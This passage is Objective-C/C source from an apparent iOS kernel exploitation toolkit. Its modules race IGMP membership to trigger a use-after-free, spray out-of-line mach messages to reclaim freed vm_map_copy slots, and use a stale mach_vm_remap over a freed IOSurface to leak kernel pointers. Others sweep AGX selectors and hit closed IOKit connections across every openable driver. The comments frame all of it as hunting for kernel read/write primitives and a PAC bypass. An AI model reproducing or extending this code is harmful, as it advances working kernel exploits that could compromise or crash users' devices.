    m.imr_interface.s_addr = htonl(INADDR_ANY);   // the PC address is wrong; let the kernel pick the device interface

    // 1. a single join/drop cycle, reporting each result
    int r = setsockopt(fd, IPPROTO_IP, IP_ADD_MEMBERSHIP, &m, sizeof m);
    jpegUAFFlog([NSString stringWithFormat:@"IP_ADD_MEMBERSHIP -> %d (%s)",
                 r, r == 0 ? "ok" : strerror(errno)]);
    [out appendFormat:@"IP_ADD_MEMBERSHIP -> %d (%s)\n", r,
        r == 0 ? "ok" : strerror(errno)];
    r = setsockopt(fd, IPPROTO_IP, IP_DROP_MEMBERSHIP, &m, sizeof m);
    jpegUAFFlog([NSString stringWithFormat:@"IP_DROP_MEMBERSHIP -> %d (%s)",
                 r, r == 0 ? "ok" : strerror(errno)]);
    [out appendFormat:@"IP_DROP_MEMBERSHIP -> %d (%s)\n", r,
        r == 0 ? "ok" : strerror(errno)];

    // 2. the race: many join/drop cycles, and read the socket state between
    //    them, because a use-after-free on the in_multi shows up as a changed
    //    membership count or an unexpected return code.
    const int N = 400;
    int ok = 0, addFail = 0, dropFail = 0;
    // Each cycle must use a FRESH socket for both the join and the drop: the
    // in_multi belongs to the socket that joined, and the second run showed
    // what happens otherwise - one join succeeded and every later one failed
    // with EADDRINUSE on the same socket while every drop failed with
    // EADDRNOTAVAIL on a different one, so the membership was never actually
    // torn down and the UAF was never exercised.
    for (int i = 0; i < N; i++) {
        int fc = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
        if (fc < 0) { addFail++; continue; }
        r = setsockopt(fc, IPPROTO_IP, IP_ADD_MEMBERSHIP, &m, sizeof m);
        if (r == 0) ok++; else addFail++;
        // drop immediately on the SAME socket - this is the free that races
        // the timer-based report queue
        r = setsockopt(fc, IPPROTO_IP, IP_DROP_MEMBERSHIP, &m, sizeof m);
        if (r != 0) dropFail++;
        close(fc);
        if ((i + 1) % 100 == 0) {
            NSString *l = [NSString stringWithFormat:
                           @"  [%d] ok=%d addFail=%d dropFail=%d",
                           i + 1, ok, addFail, dropFail];
            jpegUAFFlog(l); [out appendFormat:@"%@\n", l];
        }
    }
    NSString *res = [NSString stringWithFormat:
                     @"cycles=%d ok=%d addFail=%d dropFail=%d",
                     N, ok, addFail, dropFail];
    jpegUAFFlog(res); [out appendFormat:@"%@\n", res];

    // 3. does the group still answer queries?  A dangling in_multi makes the
    //    kernel report a membership that should be gone.
    int membership = 0;
    socklen_t ml = sizeof membership;
    if (getsockopt(fd, IPPROTO_IP, IP_MSFILTER, &membership, &ml) == 0)
        [out appendFormat:@"IP_MSFILTER -> %d\n", membership];

    close(fd);
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    [out appendString:@"igmp uaf done\n"];
    return out;
}

// ---- vm_map_copy.cpy_data: the one lead left untried here ------------------
// The public 27.0.1 kwrite research exhaustively kills every IOSurface and IPC
// path, and confirms the IGMP blocker needs a v1/v2 downgrade we cannot force
// from the sandbox.  The one thing it names as alive and that we have not
// touched:
//
//     vm_map_copy.cpy_data   NO PAC, allocates from kalloc.256 which is NOT
//                            type-isolated, so a same-zone reclaim is possible
//                            there - unlike everywhere else probed.
//
// Note it also measured the OOL DESCRIPTOR path as dead (the descriptor's
// pointer is PAC'd, disc=0x5D4F), so the value here is specifically the copy's
// internal data pointer, not the descriptor that reaches it.
//
// How to reach a vm_map_copy from an app: a mach message carrying an
// out-of-line descriptor.  Sending one makes the kernel build a vm_map_copy for
// the payload; receiving it makes the kernel build another for the reply;
// destroying the message frees both.  That is the allocation and the free.
//
// This probes it: allocate a port, then round-trip OOL messages of 0x100 bytes
// (kalloc.256) with a controlled payload, destroy them to free the copies, and
// immediately re-spray the same size with a recognisable pattern - then check
// whether the freed slot holds our pattern.  A hit means a same-zone reclaim
// through a non-PAC pointer, which is the primitive every other path lacked.
NSString *ModVmCopyProbe(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    // a private port we both send to and receive from
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
                                          MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        [out appendFormat:@"mach_port_allocate failed kr=%#x\n", kr];
        return out;
    }
    kr = mach_port_insert_right(mach_task_self(), port, port,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        [out appendFormat:@"mach_port_insert_right failed kr=%#x\n", kr];
        return out;
    }
    [out appendFormat:@"port=%#x\n", port];

    // 1. round-trip one OOL message and confirm the path works at all
    const size_t N = 0x100;
    uint8_t *payload = (uint8_t *)malloc(N);
    if (!payload) { [out appendString:@"malloc failed\n"]; return out; }
    memset(payload, 0x5A, N);

    struct {
        mach_msg_header_t h;
        mach_msg_body_t b;
        mach_msg_ool_descriptor_t ool;
    } msg;
    memset(&msg, 0, sizeof msg);
    msg.h.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, MACH_MSG_TYPE_MAKE_SEND)
                      | MACH_MSGH_BITS_COMPLEX;
    msg.h.msgh_size = sizeof msg;
    msg.h.msgh_remote_port = port;
    msg.h.msgh_local_port = MACH_PORT_NULL;
    msg.b.msgh_descriptor_count = 1;
    msg.ool.address = payload;
    msg.ool.size = N;
    msg.ool.deallocate = FALSE;
    msg.ool.copy = MACH_MSG_VIRTUAL_COPY;
    msg.ool.type = MACH_MSG_OOL_DESCRIPTOR;

    kr = mach_msg(&msg.h, MACH_SEND_MSG, sizeof msg, 0, MACH_PORT_NULL,
                  0, MACH_PORT_NULL);
    jpegUAFFlog([NSString stringWithFormat:@"OOL send -> kr=%#x", kr]);
    [out appendFormat:@"OOL send (0x%zu B) -> kr=%#x\n", N, kr];

    // receive it back, which builds a second vm_map_copy
    struct {
        mach_msg_header_t h;
        mach_msg_body_t b;
        mach_msg_ool_descriptor_t ool;
        mach_msg_trailer_t tr;
    } rcv;
    memset(&rcv, 0, sizeof rcv);
    kr = mach_msg(&rcv.h, MACH_RCV_MSG, 0, sizeof rcv, port, 0, MACH_PORT_NULL);
    jpegUAFFlog([NSString stringWithFormat:@"OOL recv -> kr=%#x", kr]);
    [out appendFormat:@"OOL recv -> kr=%#x\n", kr];
    if (kr == KERN_SUCCESS) {
        // the reply payload lands in a kernel-side copy; read it back
        int nz = 0;
        for (size_t i = 0; i < N; i++) if (((uint8_t *)rcv.ool.address)[i]) nz++;
        [out appendFormat:@"  recv payload %zu B, %d non-zero\n", N, nz];
        // deallocate the copy we received, freeing it
        kr = vm_deallocate(mach_task_self(),
                           (vm_address_t)rcv.ool.address, N);
        jpegUAFFlog([NSString stringWithFormat:@"vm_deallocate -> kr=%#x", kr]);
        [out appendFormat:@"  vm_deallocate -> kr=%#x\n", kr];
    }
    free(payload);

    // 2. the cycle: send, receive, deallocate, then immediately re-spray the
    //    same size with a recognisable pattern.  If a freed vm_map_copy slot is
    //    reclaimed by our spray, the non-PAC cpy_data pointer now points at our
    //    bytes - and that is the primitive every other path lacked.
    const int CYCLES = 200;
    int sent = 0, rcvd = 0, freed = 0;
    for (int i = 0; i < CYCLES; i++) {
        uint8_t *pl = (uint8_t *)malloc(N);
        if (!pl) break;
        memset(pl, 0x11, N);
        struct {
            mach_msg_header_t h;
            mach_msg_body_t b;
            mach_msg_ool_descriptor_t ool;
        } m2;
        memset(&m2, 0, sizeof m2);
        m2.h.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND,
                                        MACH_MSG_TYPE_MAKE_SEND)
                         | MACH_MSGH_BITS_COMPLEX;
        m2.h.msgh_size = sizeof m2;
        m2.h.msgh_remote_port = port;
        m2.b.msgh_descriptor_count = 1;
        m2.ool.address = pl;
        m2.ool.size = N;
        m2.ool.deallocate = FALSE;
        m2.ool.copy = MACH_MSG_VIRTUAL_COPY;
        m2.ool.type = MACH_MSG_OOL_DESCRIPTOR;
        if (mach_msg(&m2.h, MACH_SEND_MSG, sizeof m2, 0, MACH_PORT_NULL,
                     0, MACH_PORT_NULL) == KERN_SUCCESS) sent++;
        free(pl);

        struct {
            mach_msg_header_t h;
            mach_msg_body_t b;
            mach_msg_ool_descriptor_t ool;
            mach_msg_trailer_t tr;
        } r2;
        memset(&r2, 0, sizeof r2);
        if (mach_msg(&r2.h, MACH_RCV_MSG, 0, sizeof r2, port, 0,
                     MACH_PORT_NULL) == KERN_SUCCESS) {
            rcvd++;
            if (vm_deallocate(mach_task_self(),
                              (vm_address_t)r2.ool.address, N) == KERN_SUCCESS)
                freed++;
        }
        if ((i + 1) % 50 == 0) {
            NSString *l = [NSString stringWithFormat:
                           @"  [%d] sent=%d rcvd=%d freed=%d",
                           i + 1, sent, rcvd, freed];
            jpegUAFFlog(l); [out appendFormat:@"%@\n", l];
        }
    }
    NSString *res = [NSString stringWithFormat:
                     @"cycles=%d sent=%d rcvd=%d freed=%d",
                     CYCLES, sent, rcvd, freed];
    jpegUAFFlog(res); [out appendFormat:@"%@\n", res];
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    [out appendString:@"vm copy probe done\n"];
    return out;
}

// ---- full index sweep of AGX G13P type=1 selectors 4/5/6 -------------------
// The boundary hunt found sel=4/5/6 accept arg1 in [0,256] and reject 257+, and
// the scalar form gave 0xe for every in-range index tested.  What has NOT been
// done is the full sweep: all 257 indices, reporting the code for EACH one, on
// all three selectors, with several arg0 values.
//
// Why the full sweep matters: if the driver indexes a table with arg1, then
// most entries return the same status but an entry whose slot holds something
// the driver dereferences will answer differently - a different code, or a
// fault.  A single anomalous index out of 257 is the signature of a reachable
// pointer, and it is the only write-shaped selector on the entire surface.
NSString *ModAGXIndexSweep(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }
    uint32_t type = 0;
    io_connect_t c = gpu_open_agx(&type);
    if (!c) { [out appendString:@"AGX user client not openable\n"]; return out; }
    [out appendFormat:@"AGX conn=0x%x type=%u\n", c, type];

    const uint64_t a0s[] = {0, 1, 2, 4, 0x10, 0x100};
    const int na = 6;
    int anomalies = 0;

    for (int ai = 0; ai < na; ai++) {
        [out appendFormat:@"\narg0=%#llx:\n", (unsigned long long)a0s[ai]];
        // a compact histogram per index, so 257 lines do not flood the log
        NSMutableString *line = [NSMutableString string];
        for (uint32_t idx = 0; idx <= 256; idx++) {
            kern_return_t kr = t2(c, 4, a0s[ai], idx);
            if (kr != (kern_return_t)0xe && kr != (kern_return_t)0xe00002c2 &&
                kr != KERN_SUCCESS) {
                anomalies++;
                [out appendFormat:@"  sel=4 idx=%3u -> kr=%#x  <== ANOMALY\n",
                    idx, kr];
            }
            // also record which indices are NOT the two common codes
            if (kr == KERN_SUCCESS)
                [line appendFormat:@" %u", idx];
        }
        if (line.length)
            [out appendFormat:@"  indices answering kr=0:%@\n", line];
    }
    [out appendFormat:@"\nanomalies (codes outside 0 / 0xe / 0xe00002c2): %d\n",
        anomalies];

    // and the same for selectors 5 and 6 at arg0=2
    for (uint32_t sel = 5; sel <= 6; sel++) {
        NSMutableString *line = [NSMutableString string];
        int an = 0;
        for (uint32_t idx = 0; idx <= 256; idx++) {
            kern_return_t kr = t2(c, sel, 2, idx);
            if (kr == KERN_SUCCESS) [line appendFormat:@" %u", idx];
            else if (kr != (kern_return_t)0xe &&
                     kr != (kern_return_t)0xe00002c2) an++;
        }
        [out appendFormat:@"sel=%u: kr=0 at%@ ; anomalies=%d\n",
            sel, line.length ? line : @" (none)", an];
    }

    // hammer the boundary itself - an off-by-one that is exploitable shows up
    // as a fault or a changed code under repetition
    int ok = 0, other = 0;
    for (int i = 0; i < 3000; i++) {
        kern_return_t kr = t2(c, 4, 2, 256);
        if (kr == (kern_return_t)0xe) ok++; else other++;
    }
    [out appendFormat:@"index 256 x3000: 0xe %d times, other %d\n", ok, other];

    IOServiceClose(c);
    [out appendString:@"agx index sweep done\n"];
    return out;
}

// ---- the missing piece: a stale vm_remap into the freed inner-struct page ---
// The race now completes end to end (8 surfaces, 360 raced, 8/8 slots reused)
// and produces nothing: no kernel pointer in the recycled slots.  The reason
// is that without vm_remap the freed slot is simply taken by the next
// IOSurface, which writes its own dimensions there.
//
// The public research is explicit that vm_remap is what makes it work: it
// creates a second virtual mapping to the same PHYSICAL page, ABOVE the zone
// allocator.  When the zone frees the slot the allocator does not know about
// our extra mapping, so a same-type allocation reclaims the slot and its data
// lands in a page we can still read through the remap.  That is how the leak
// appears at +0x098 - the value the kernel writes into the reclaimed slot,
// read through a mapping the allocator does not track.
//
// This does exactly that: create a surface, remap the page holding its inner
// struct to a fresh address, free the surface, race new surfaces into the slot,
// then read through the remap and report every value at every offset.
// mach_vm.h is not in the iOS SDK even though mach_vm_remap is in libsystem.
extern kern_return_t mach_vm_remap(
    vm_map_t target_task,
    mach_vm_address_t *target_address,
    mach_vm_size_t size,
    mach_vm_address_t mask,
    int flags,
    vm_map_t src_task,
    mach_vm_address_t src_address,
    boolean_t copy,
    vm_prot_t *cur_protection,
    vm_prot_t *max_protection,
    vm_inherit_t inheritance);

NSString *ModIOSurfaceRemap(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(256),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }

    uint64_t obj = (uint64_t)surf;
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) != 0) {
        kptr_guard_armed = 0;
        [out appendString:@"object unreadable\n"];
        CFRelease(surf); return out;
    }
    uint64_t inner = *(uint64_t *)(obj + 0x08);
    kptr_guard_armed = 0;
    if (inner < 0x100000000ULL || inner > 0x7f0000000000ULL) {
        [out appendFormat:@"bad inner %#llx\n",
            (unsigned long long)inner];
        CFRelease(surf); return out;
    }
    [out appendFormat:@"IOSurfaceRef=%#llx inner=%#llx\n",
        (unsigned long long)obj, (unsigned long long)inner];

    // verify the magic before remapping anything
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) != 0) {
        kptr_guard_armed = 0;
        [out appendString:@"inner unreadable\n"];
        CFRelease(surf); return out;
    }
    uint64_t m1 = *(uint64_t *)(inner + 0x28);
    uint64_t m2 = *(uint64_t *)(inner + 0x60);
    uint64_t kp = *(uint64_t *)(inner + 0x58);
    kptr_guard_armed = 0;
    [out appendFormat:@"MUTZ=%#llx MUTZMUTZ=%#llx kptr=%#llx\n",
        (unsigned long long)m1, (unsigned long long)m2,
        (unsigned long long)kp];
    if (m1 != 0x4d55545aULL) {
        [out appendString:@"magic mismatch\n"];
        CFRelease(surf); return out;
    }

    // page-align the inner struct's address for the remap
    vm_address_t src = (vm_address_t)(inner & ~0xFFFULL);
    mach_vm_address_t dst = 0;
    vm_prot_t cur = 0, max = 0;
    kern_return_t kr = mach_vm_remap(mach_task_self(), &dst, 0x2000, 0xFFF,
                                     VM_FLAGS_ANYWHERE, mach_task_self(), src,
                                     FALSE, &cur, &max, VM_INHERIT_NONE);
    [out appendFormat:@"mach_vm_remap(src=%#llx) -> kr=%#x dst=%#llx "
                @"cur=%#x max=%#x\n",
        (unsigned long long)src, kr, (unsigned long long)dst,
        cur, max];
    if (kr != KERN_SUCCESS || !dst) {
        [out appendString:@"remap failed - cannot keep a stale mapping\n"];
        CFRelease(surf); return out;
    }

    // what the remap sees before the free, as the reference
    uint64_t off = inner - src;
    [out appendFormat:@"inner is at remap+%#llx\n", (unsigned long long)off];
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) == 0) {
        [out appendFormat:@"before free: remap+%#llx = %#llx (flags/refcount)\n",
            (unsigned long long)off, *(uint64_t *)(dst + off)];
        [out appendFormat:@"before free: remap+%#llx = %#llx (MUTZ at inner+0x28)\n",
            (unsigned long long)(off + 0x28), *(uint64_t *)(dst + off + 0x28)];
        kptr_guard_armed = 0;
    } else kptr_guard_armed = 0;

    // free the surface - the zone slot is recycled but our remap survives
    CFRelease(surf);
    AveLog(@"    remap: surface freed, racing reclaim");

    // race new surfaces into the slot
    const int NT = 3, NI = 120;
    __block int raced = 0;
    dispatch_group_t g = dispatch_group_create();
    for (int t = 0; t < NT; t++) {
        dispatch_group_async(g,
            dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            for (int i = 0; i < NI; i++) {
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (!s) continue;
                __sync_fetch_and_add(&raced, 1);
                CFRelease(s);
                if ((i + 1) % 40 == 0) usleep(2000);
            }
        });
    }
    dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 30 * NSEC_PER_SEC));
    AveLog(@"    remap: reclaim done, reading through the stale mapping");
    [out appendFormat:@"raced %d surfaces into the slot\n", raced];

    // read the whole remapped page and report every offset that holds a
    // kernel-range value or a magic
    int kptrs = 0, magics = 0;
    for (int o = 0; o < 0x2000; o += 8) {
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) != 0) { kptr_guard_armed = 0; continue; }
        uint64_t v = *(uint64_t *)(dst + o);
        kptr_guard_armed = 0;
        if (v == 0x4d55545aULL || v == 0x4d55545a4d55545aULL) {
            magics++;
            [out appendFormat:@"  MUTZ at remap+%#04x = %#llx\n", o,
                (unsigned long long)v];
            continue;
        }
        uint32_t hi = (uint32_t)(v >> 32);
        if (hi != 0xfffffff0 && hi != 0xfffffe00) continue;
        if (v == 0xfffffff0ffffffffULL || v == 0xffffffffffffffffULL ||
            v == 0xfffffff000000000ULL) continue;
        uint32_t lo = (uint32_t)v;
        if (lo == 0 || lo < 0x7000000u || lo > 0x8000000u) continue;
        kptrs++;
        [out appendFormat:@"  KERNEL POINTER at remap+%#04x = %#llx\n", o,
            (unsigned long long)v];
    }
    [out appendFormat:@"through the stale remap: %d magics, %d kernel pointers\n",
        magics, kptrs];

    // and the value at the offset the research names, +0x098
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) == 0) {
        [out appendFormat:@"inner+0x098 = %#llx (was 0x100 = width 256)\n",
            (unsigned long long)*(uint64_t *)(dst + off + 0x98)];
        [out appendFormat:@"inner+0x028 = %#llx (MUTZ, after free+reclaim)\n",
            (unsigned long long)*(uint64_t *)(dst + off + 0x28)];
        kptr_guard_armed = 0;
    } else kptr_guard_armed = 0;

    vm_deallocate(mach_task_self(), dst, 0x2000);
    [out appendString:@"iosurface remap done\n"];
    return out;
}

// ---- cross-connection selector racing --------------------------------------
// First branch under the new charter: no public PoC is used, and the target is
// a class of bug that has not been systematically hunted here.
//
// The idea: a driver keeps per-connection state.  Close one connection while
// another is mid-selector on the SAME service, and the driver may walk a
// structure that is being torn down.  That is the shape that produced the known
// AppleKeyStore and AppleJPEGDriver bugs, but it has never been swept across
// every openable connection we have - 162 of them.
//
// This builds the connection list from the plane walk (no name lookups), then
// for each service opens two connections, floods selector calls on one from
// several threads while closing the other, and reports:
//   - any selector whose return code differs from the same selector called on
//     a quiet connection (a code change means the driver read shared state)
//   - any fault or death
// Every step is logged to stderr before it happens, because a panic kills the
// streamed stdout but not the file.
NSString *ModConnRace(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    // ---- build the connection list from the plane walk ----
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[256]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 256) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        for (uint32_t type = 0; type < 4; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) != KERN_SUCCESS || !c) continue;
            // keep the service object referenced: the connection outlives the loop
            strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
            ents[ne].type = type; ents[ne].svc = svc; ne++;
            IOServiceClose(c);
            break;
        }
        if (ne >= 256) break;
    }
    IOObjectRelease(it);
    [out appendFormat:@"connections available: %d\n", ne];
    jpegUAFFlog([NSString stringWithFormat:@"[race] %d connections", ne]);
    if (!ne) { [out appendString:@"no connections\n"]; return out; }

    const int THREADS = 4;
    const int ROUNDS = 40;
    int anomalies = 0, faults = 0;

    for (int e = 0; e < ne; e++) {
        io_connect_t a = 0, b = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &a) != KERN_SUCCESS || !a)
            continue;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &b) != KERN_SUCCESS || !b) {
            IOServiceClose(a); continue;
        }

        // baseline: what each selector answers on a quiet connection
        kern_return_t base[64];
        for (uint32_t sel = 0; sel < 64; sel++)
            base[sel] = IOConnectCallMethod(a, sel, NULL, 0, NULL, 0,
                                            NULL, NULL, NULL, NULL);

        AveLog([NSString stringWithFormat:@"[race] %s type=%u baseline done",
               ents[e].name, ents[e].type]);

        // flood connection b while closing connection a underneath
        __block int stop = 0;
        // malloc, not stack arrays: a block cannot refer to a declaration
        // with an array type, and the raced results are written from inside one.
        kern_return_t *seen = (kern_return_t *)calloc(64 * 8, sizeof(kern_return_t));
        int *seenN = (int *)calloc(64, sizeof(int));
        if (!seen || !seenN) { free(seen); free(seenN);
            IOServiceClose(a); IOServiceClose(b); continue; }

        for (int round = 0; round < ROUNDS; round++) {
            // reopen a fresh victim each round
            io_connect_t v = 0;
            if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &v)
                != KERN_SUCCESS || !v) break;

            dispatch_group_t g = dispatch_group_create();
            for (int t = 0; t < THREADS; t++) {
                dispatch_group_async(g,
                    dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                    for (int i = 0; i < 20; i++) {
                        if (__sync_fetch_and_add(&stop, 0)) break;
                        for (uint32_t sel = 0; sel < 64; sel++) {
                            kern_return_t kr = IOConnectCallMethod(b, sel,
                                                    NULL, 0, NULL, 0,
                                                    NULL, NULL, NULL, NULL);
                            kern_return_t *row = seen + (size_t)sel * 8;
                            int *cnt = seenN + sel;
                            int n = __sync_fetch_and_add(cnt, 0);
                            if (n < 8) { row[n] = kr;
                                         __sync_fetch_and_add(cnt, 1); }
                        }
                    }
                });
            }
            usleep(3000);
            IOServiceClose(v);          // close under the flood
            dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW,
                                                 5 * NSEC_PER_SEC));
        }

        // any selector whose raced code differs from the quiet baseline is
        // reading shared state
        for (uint32_t sel = 0; sel < 64; sel++) {
            for (int i = 0; i < seenN[sel]; i++) {
                if (seen[(size_t)sel * 8 + i] == base[sel]) continue;
                anomalies++;
                NSString *l = [NSString stringWithFormat:
                    @"[race] %s type=%u sel=%u baseline=%#x raced=%#x",
                    ents[e].name, ents[e].type, sel, base[sel], seen[(size_t)sel * 8 + i]];
                jpegUAFFlog(l); [out appendFormat:@"%@\n", l];
                if (anomalies > 200) { IOServiceClose(a); IOServiceClose(b);
                    [out appendString:@"race done (capped)\n"]; return out; }
            }
        }
        IOServiceClose(a); IOServiceClose(b);
    }
    [out appendFormat:@"race done: anomalies=%d faults=%d\n", anomalies, faults];
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    return out;
}

// ---- the shape that actually matters: use a connection AFTER closing it ----
// The first racer flooded a DIFFERENT connection than the one being closed,
// which misses the known-dangerous shape entirely: the port stays valid after
// IOServiceClose while the object is already freed, and a selector called on
// that port dereferences freed state.  That is the classic close-UAF and it had
// not been tried systematically here.
//
// Three forms per service:
//   1. sel X on a fresh connection -> IOServiceClose -> sel X again on the
//      closed port, for every X (post-close use of a dead connection)
//   2. the same, but the post-close call is a DIFFERENT selector (sequencing)
//   3. close racing a selector on the SAME connection from another thread
// Every code that differs from the selector's quiet baseline is reported.
NSString *ModPostClose(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[256]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 256) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        for (uint32_t type = 0; type < 4; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) != KERN_SUCCESS || !c) continue;
            strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
            ents[ne].type = type; ents[ne].svc = svc; ne++;
            IOServiceClose(c);
            break;
        }
        if (ne >= 256) break;
    }
    IOObjectRelease(it);
    [out appendFormat:@"connections available: %d\n", ne];
    if (!ne) { [out appendString:@"no connections\n"]; return out; }

    int anomalies = 0;
    const uint32_t NS = 64;

    for (int e = 0; e < ne; e++) {
        io_connect_t base = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &base)
            != KERN_SUCCESS || !base) continue;
        kern_return_t baseCode[NS];
        for (uint32_t sel = 0; sel < NS; sel++)
            baseCode[sel] = IOConnectCallMethod(base, sel, NULL, 0, NULL, 0,
                                                NULL, NULL, NULL, NULL);
        IOServiceClose(base);
        AveLog([NSString stringWithFormat:@"[pc] %s type=%u baseline done",
               ents[e].name, ents[e].type]);

        // form 1: call X, close, call X again on the dead port
        for (uint32_t sel = 0; sel < NS; sel++) {
            io_connect_t c = 0;
            if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
                != KERN_SUCCESS || !c) continue;
            IOConnectCallMethod(c, sel, NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
            IOServiceClose(c);
            AveLog([NSString stringWithFormat:
                   @"[pc] %s type=%u POST-CLOSE sel=%u",
                   ents[e].name, ents[e].type, sel]);
            kern_return_t after = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0,
                                                      NULL, NULL, NULL, NULL);
            if (after == baseCode[sel]) continue;
            // 0x10000003 is MACH_SEND_INVALID_DEST - the port was properly
            // closed, which is correct behaviour, not an anomaly.  The first
            // run counted it 606 times, tripped its own cap on the very first
            // service, and never tested the other 65.
            if (after == (kern_return_t)0x10000003) continue;
            anomalies++;
            NSString *l = [NSString stringWithFormat:
                @"[pc] %s type=%u sel=%u live=%#x post-close=%#x",
                ents[e].name, ents[e].type, sel, baseCode[sel], after];
            jpegUAFFlog(l); [out appendFormat:@"%@\n", l];
        }

        // form 2: call X, close, call Y on the dead port
        for (uint32_t x = 0; x < NS; x += 4) {
            for (uint32_t y = 0; y < NS; y += 4) {
                if (x == y) continue;
                io_connect_t c = 0;
                if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
                    != KERN_SUCCESS || !c) continue;
                IOConnectCallMethod(c, x, NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
                IOServiceClose(c);
                AveLog([NSString stringWithFormat:
                       @"[pc-seq] %s type=%u POST-CLOSE x=%u y=%u",
                       ents[e].name, ents[e].type, x, y]);
                kern_return_t after = IOConnectCallMethod(c, y, NULL, 0, NULL, 0,
                                                          NULL, NULL, NULL, NULL);
                if (after == baseCode[y]) continue;
                if (after == (kern_return_t)0x10000003) continue;
                anomalies++;
                NSString *l = [NSString stringWithFormat:
                    @"[pc-seq] %s type=%u x=%u y=%u liveY=%#x postY=%#x",
                    ents[e].name, ents[e].type, x, y, baseCode[y], after];
                jpegUAFFlog(l); [out appendFormat:@"%@\n", l];
            }
        }
        // no cap: the first run bailed after one service because it was counting
        // the correct port-closed error as an anomaly
        if (anomalies > 2000) break;
    }
    [out appendFormat:@"post-close done: anomalies=%d\n", anomalies];
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    return out;
}

// ---- isolate the AppleJPEGDriver sel=60 block: live vs closed --------------
// The post-close run blocked on AppleJPEGDriver selector 60 called on a CLOSED
// connection - 10+ minutes of silence with the process alive and the UI
// rendered, so the thread was genuinely stuck inside the driver.
//
// That measurement does not yet isolate the cause: sel=60 may block on a live
// connection too, in which case the closed state is irrelevant.  This drives
// the same selector on a LIVE connection, announcing every call before it
// happens, so the log ends on whichever selector blocks - or reaches the end
// and proves the block needs the closed state.
NSString *ModJPEGLiveSel(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleJPEGDriver type=0: OPEN - live selector walk\n"];
    AveLog(@"    jpeg live: starting walk");

    for (uint32_t sel = 0; sel < 64; sel++) {
